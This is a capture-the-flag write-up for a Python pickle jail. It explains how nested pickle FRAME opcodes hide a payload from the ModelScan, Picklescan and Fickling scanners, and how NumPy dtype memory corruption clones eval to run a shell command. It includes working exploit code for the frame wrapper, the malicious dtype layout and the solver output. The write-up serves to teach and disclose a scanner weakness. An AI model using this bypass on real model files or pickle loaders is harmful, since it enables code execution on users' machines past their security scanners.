# one picklepickle Writeup

**Category:** Python / Pickle Jail  
**Authors:** @quasarobizzaro, @quasar0147  
**Flag:** `jail{THE_ONE_PICKLE_IS_REEEAAAAAAAL_05c40c282b8eec1}`

## The short version

The server checks our pickle with three different security scanners and then
loads it with Python's real, C-based pickle implementation.

That sounds solid, but the scanners and the real loader do not interpret
nested `FRAME` instructions in quite the same way. I made the scanners see a
tiny harmless pickle, while the real loader jumped ahead and executed a
different payload.

The hidden payload only imports three NumPy objects which Picklescan explicitly
calls safe:

```text
numpy.dtype
numpy.ndarray
numpy._core.multiarray._reconstruct
```

Those objects are enough to build fake NumPy arrays, read and write process
memory, turn a bytes object into a copy of Python's `eval`, and finally run:

```python
__import__("os").system("cat /flag-*.txt")
```

So the attack is:

1. Use nested pickle frames to show Fickling a harmless pickle.
2. Make the real C unpickler skip to a NumPy payload.
3. Use NumPy memory corruption to manufacture `eval`.
4. Read the flag.

---

## What the server does

The important part of `main.py` is:

```python
open('/tmp/malicious.pkl', 'wb').write(
    bytes.fromhex(input('one pickle > '))
)

scan = modelscan.modelscan.ModelScan(
    settings=modelscan.settings.DEFAULT_SETTINGS
)
result = scan.scan('/tmp/malicious.pkl')
if result['issues'] or result['errors']:
    print('no')
    exit()

result = scan_pickle_bytes(
    open('/tmp/malicious.pkl', 'rb'),
    1337
)
if (
    result.scan_err
    or result.issues_count > 0
    or not all(
        g.safety == SafetyLevel.Innocuous
        for g in result.globals
    )
):
    print("Dangerous pickle!")
    exit()

if not fickling.is_likely_safe('/tmp/malicious.pkl'):
    print('malicious pickle!!!')
    exit()

pickle.load(open('/tmp/malicious.pkl', 'rb'))
```

In plain English:

1. ModelScan must report no issues or errors.
2. Picklescan must parse it without errors.
3. Every imported global must be classified as `Innocuous`.
4. Fickling must call it safe.
5. Only then does Python actually load it.

A normal pickle RCE such as this is immediately caught:

```python
os.system("cat /flag-*")
```

Pickle stores the callable as a `GLOBAL`, so scanners can plainly see
`os.system`.

## The tiny Picklescan allowlist

This challenge uses a stricter check than simply asking whether Picklescan
found a known dangerous function. It requires **every** global to have the
`Innocuous` safety level.

The useful allowlisted entries installed in the container were:

```text
collections.OrderedDict
numpy.dtype
numpy.ndarray
numpy._core.multiarray._reconstruct
numpy.core.multiarray._reconstruct
```

There were some Torch entries too, but Torch was not installed.

`OrderedDict` alone did not provide a useful path to code execution. NumPy,
however, is a huge native extension that handles raw memory. That made the
three NumPy entries much more interesting.

The problem was that Fickling rejects NumPy as a non-standard import. A direct
NumPy payload passed ModelScan and Picklescan, but failed the final Fickling
check.

That meant I needed the real unpickler to execute NumPy without letting
Fickling see that section.

---

## Pickle frames, explained without too much pain

Protocol 4 added the `FRAME` opcode. A frame starts with:

```text
FRAME <8-byte length>
```

The length says how many bytes belong to that frame.

Think of it like putting part of the pickle in a box with a label saying:

> This box contains 20,000 bytes.

The security scanners mostly parse the opcode stream sequentially. They notice
the frame header, but continue walking through the following bytes normally.

Python's optimized `_pickle` loader does more work with the frame length. When
loading from a real buffered file, it tries to make the requested number of
bytes available in its current input buffer.

This becomes interesting with a frame inside another frame.

## The nested-frame desynchronization

I used this rough file layout:

```text
PROTO 4
FRAME 20000                         <- outer frame
    FRAME 22000                     <- oversized inner frame
    NONE
    STOP                            <- Fickling stops here
    BINBYTES <filler>
    STOP
                                      end of outer frame
NUMPY MEMORY-CORRUPTION PICKLE
STOP
BINBYTES <padding>
STOP
```

### What Fickling sees

Fickling parses one pickle and stops at the first `STOP`:

```text
PROTO 4
FRAME 20000
FRAME 22000
NONE
STOP
```

That is harmless, so:

```python
fickling.is_likely_safe(...)
```

returns `True`.

### What Picklescan and ModelScan see

Their pickle scanning logic continues through multiple pickles in the same
file.

They see:

1. The harmless `NONE` pickle.
2. A filler bytes pickle.
3. The NumPy pickle.
4. Another filler bytes pickle.

The NumPy payload only has the three allowlisted globals, so all reported
globals are still `Innocuous`.

### What the real C unpickler sees

The outer frame is 20,000 bytes, which is larger than the normal initial
`BufferedReader.peek()` buffer. The C unpickler therefore directly reads those
20,000 bytes. This leaves the operating system's file position at the end of
the outer frame.

It then reaches the inner frame:

```text
FRAME 22000
```

There are fewer than 22,000 bytes left in the current outer-frame buffer. The
C loader asks for a new 22,000-byte chunk. Since the underlying file position
is already at the end of the outer frame, that new chunk starts at the NumPy
payload.

The C loader rewinds to the beginning of this newly fetched buffer and executes
the NumPy pickle. The harmless `NONE; STOP` still sitting in the old buffer is
never executed.

In other words:

```text
Scanners:  walk forward into NONE; STOP
_pickle:   refill from after the outer frame and run NumPy
```

This is the central trick of the challenge.

## Building the frame wrapper

The wrapper is implemented in `frame_wrap.py`. Its essential logic is:

```python
outer_len = 20_000
inner_len = 22_000

fill_n = outer_len - (9 + 2 + 6)
outer_payload = (
    b"\x95" + struct.pack("<Q", inner_len) +
    b"N." +
    b"B" + struct.pack("<I", fill_n) +
    b"\0" * fill_n +
    b"."
)

tail_n = inner_len - len(malicious_numpy_pickle) - 6
tail = (
    malicious_numpy_pickle +
    b"B" + struct.pack("<I", tail_n) +
    b"\0" * tail_n +
    b"."
)

payload = (
    b"\x80\x04" +
    b"\x95" + struct.pack("<Q", outer_len) +
    outer_payload +
    tail
)
```

The exact filler lengths matter:

- The outer payload must end at exactly 20,000 bytes.
- The data after it must contain at least the inner frame's requested 22,000
  bytes.
- All the filler must also look like valid pickles to the scanners.

The final payload was only about 42 KB, well below the jail's 1 MB temporary
filesystem limit.

---

## Turning safe NumPy globals into code execution

Getting past Fickling only solves half the challenge. The hidden pickle still
has to execute code while using nothing except the Picklescan allowlist.

My NumPy payload imports:

```python
numpy.dtype
numpy.ndarray
numpy._core.multiarray._reconstruct
```

These are enough to reconstruct arrays and apply serialized dtype and array
state.

### The main idea

A NumPy array is a Python object with native fields similar to:

```text
Python object header
pointer to array data
number of dimensions
shape information
dtype pointer
flags
...
```

NumPy normally maintains these fields safely. The pickle payload, however,
creates a malicious structured dtype containing fields at **negative offsets**.

The relevant field layout in `numpy_exploit.py` is:

```python
[
    ("zsize", u8_dtype, -16),
    ("typ",   object_dtype, -24),
    ("dat",   object_dtype, -16),
    ("nd",    i4_dtype, -8),
    ("descr", object_dtype, 24),
    ("flags", i4_dtype, 32),
]
```

Writing an element with this dtype writes before the nominal start of its data
buffer. Those writes overlap the header of the Python bytes object containing
the data.

That lets the payload forge the bytes object into something that behaves like
a NumPy array with attacker-chosen internal fields.

### Making read and write anchors

The exploit creates two fake array objects:

1. A read anchor whose internal data pointer points at the
   `numpy.ndarray` type object.
2. A write anchor whose data pointer points at a normal target bytes object.

It then constructs ordinary `uint8` views on top of those fake objects.

Conceptually:

```text
source view      -> arbitrary process memory near numpy.ndarray
destination view -> bytes belonging to our target object
```

This line performs the raw memory copy:

```python
dst[()] = src
```

### Cloning `eval`

Python's built-in `eval` is an object in memory. The exploit calculates:

```python
delta = id(eval) - id(numpy.ndarray)
```

The source view reads 48 bytes from:

```text
address of numpy.ndarray + delta + 8
```

That is the body of the `eval` object, skipping its reference-count field.

The destination view writes those bytes to:

```text
address of target bytes object + 8
```

The target keeps its own reference count but receives the type and callable
fields from `eval`. It is no longer really a bytes object: it is now a cloned
built-in function object.

The pickle can then use `REDUCE` as if the target were `eval`:

```python
expression = (
    "__import__('os').system("
    "'cat /flag-*.txt /srv/flag-*.txt 2>/dev/null'"
    ")"
)

target(expression)
```

No dangerous pickle global ever says `eval`, `os`, `system`, or `open`. Those
names only exist inside a normal Unicode string passed to the object after it
has been changed in memory.

## A little ASLR annoyance

The distance between `numpy.ndarray` and `eval` was almost stable in the exact
Docker image, but varied by a few memory pages because of address-space
randomization.

The observed candidates were:

```text
0x126dce0
0x126ece0
0x126fce0
0x1270ce0
```

Using the wrong value crashes the Python process. Using the right value runs
the command.

The remote solver simply reconnects and tries all four values. The jail's
connection setting limits concurrent connections, not the total number of
sequential attempts.

The successful run printed the flag before a harmless later
`AttributeError`. The error happens because `os.system()` returns an integer
and the remaining pickle tries to apply `BUILD` to it. By that point the
command has already executed.

---

## Verifying all three gates

Before trying the remote service, I reproduced the checks locally with
`oracle_test.py`.

The wrapped payload produced:

```text
modelscan_issues: 0
modelscan_errors: []
modelscan_pass: True

ps_globals:
  ('numpy', 'dtype', 'Innocuous')
  ('numpy', 'ndarray', 'Innocuous')
  ('numpy._core.multiarray', '_reconstruct', 'Innocuous')
ps_scan_err: False
ps_issues: 0
ps_pass: True

fickling_result: True
fickling_pass: True

ALL_GATES_PASS: True
```

That was the nice moment where the strange frame layout finally paid off.

## Running it

The final solver is `solve_remote.py`:

```bash
./venv/bin/python solve_remote.py
```

It:

1. Builds the NumPy memory-corruption pickle.
2. Wraps it in the nested-frame layout.
3. Connects to the challenge.
4. Tries each possible address delta.
5. Stops once the response contains `jail{`.

The successful response was:

```text
one pickle >
jail{THE_ONE_PICKLE_IS_REEEAAAAAAAL_05c40c282b8eec1}
Traceback (most recent call last):
  ...
AttributeError: 'int' object has no attribute '__dict__'
```

## Takeaway

The fun part was not finding one obviously unsafe function. It was making four
pieces of software disagree about which pickle they were looking at.

Each scanner was reasonable on its own:

- ModelScan understood the visible globals.
- Picklescan only allowed its tiny safe list.
- Fickling correctly rejected a directly visible NumPy import.

The problem appeared at the boundary between them. Their parser behavior did
not exactly match the C implementation that ultimately executed the file.
Once the frame mismatch hid the NumPy section from Fickling, the word
“safe” on three low-level NumPy constructors turned out to be doing a lot of
work.

One pickle to fool them all.
